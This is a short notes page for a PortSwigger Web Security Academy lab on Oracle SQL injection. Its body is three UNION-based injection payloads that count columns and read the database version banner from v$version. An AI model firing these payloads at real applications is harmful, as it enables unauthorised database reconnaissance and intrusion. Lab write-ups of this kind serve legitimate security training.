---
description: >-
  Identification of the DBMS and Its Version Oracle notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Identification of the DBMS and Its Version Oracle

### SQL Injection Attack, Querying the Database Type and Version on Oracle

{% embed url="https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle" %}

This lab contains a SQL injection vulnerability in the product category filter. You can use a UNION attack to retrieve the results from an injected query.

To solve the lab, display the database version string.

<pre class="language-sql"><code class="lang-sql">' order by 2-- -
' union select '1','2' from dual-- -
<strong>' union select 'hello',banner from v$version-- -
</strong></code></pre>
